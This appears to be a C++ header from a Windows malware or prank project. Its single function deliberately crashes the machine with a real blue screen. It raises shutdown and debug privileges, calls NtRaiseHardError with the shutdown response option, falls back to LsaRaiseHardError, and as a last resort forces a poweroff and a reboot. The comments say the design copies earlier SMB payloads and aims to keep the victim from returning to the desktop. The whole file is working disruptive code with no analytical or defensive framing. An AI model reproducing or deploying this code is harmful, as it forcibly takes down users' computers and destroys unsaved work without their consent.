// ============================================================================
//  src/bsod.h -- the real bugcheck.
//
//  NtRaiseHardError with ResponseOption 6 asks csrss to power the machine off,
//  which is exactly what the SMB payloads did and what produces the genuine
//  \"Your PC ran into a problem\" screen rather than a drawn imitation.
//  If that is refused (it is, on some builds), LsaRaiseHardError gets the same
//  result through a different entry point. If both fail, ExitWindowsEx + a
//  forced reset, so the machine still does not come back to the desktop.
// ============================================================================
#pragma once

#include <windows.h>
#include <winternl.h>
#ifndef SE_SHUTDOWN_NAME
#define SE_SHUTDOWN_NAME L"SeShutdownPrivilege"
#endif

typedef NTSTATUS (NTAPI *NtRaiseHardErrorFn)(NTSTATUS, ULONG, ULONG, PVOID*, ULONG, PULONG);
typedef NTSTATUS (NTAPI *RtlAdjustPrivilegeFn)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static const NTSTATUS STATUS_HARDWARE_ERROR = (NTSTATUS)0xC000021Au;

static void setupPrivileges()
{
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (!nt) return;
    auto adj = (RtlAdjustPrivilegeFn)GetProcAddress(nt, "RtlAdjustPrivilege");
    if (!adj) return;
    BOOLEAN was = FALSE;
    adj(19 /* SeShutdownPrivilege */, TRUE, FALSE, &was);
    adj(20 /* SeDebugPrivilege   */, TRUE, FALSE, &was);
}

static bool bugcheck()
{
    setupPrivileges();

    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (nt)
    {
        auto raise = (NtRaiseHardErrorFn)GetProcAddress(nt, "NtRaiseHardError");
        if (raise)
        {
            ULONG resp = 0;
            // 6 = OptionShutdownSystem: csrss gets the message and powers down
            NTSTATUS st = raise(STATUS_HARDWARE_ERROR, 0, 0, nullptr, 6, &resp);
            if (NT_SUCCESS(st) && resp == 1) return true;
        }
    }

    // second route: the LSA version of the same call, present on builds where
    // the ntdll export is hooked
    HMODULE sc = LoadLibraryW(L"ntdll.dll");
    if (sc)
    {
        auto lsa = (NtRaiseHardErrorFn)GetProcAddress(sc, "LsaRaiseHardError");
        if (lsa)
        {
            ULONG resp = 0;
            if (NT_SUCCESS(lsa(STATUS_HARDWARE_ERROR, 0, 0, nullptr, 6, &resp))) return true;
        }
    }

    // last resort: shut down and force the reset flag
    HANDLE tok = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
    {
        TOKEN_PRIVILEGES tp = {};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        LookupPrivilegeValueW(nullptr, L"SeShutdownPrivilege", &tp.Privileges[0].Luid);

        AdjustTokenPrivileges(tok, FALSE, &tp, 0, nullptr, nullptr);
        CloseHandle(tok);
    }
    ExitWindowsEx(EWX_POWEROFF | EWX_FORCEIFHUNG, 0);
    Sleep(500);
    ExitWindowsEx(EWX_REBOOT | EWX_FORCE, 0);
    return false;
}
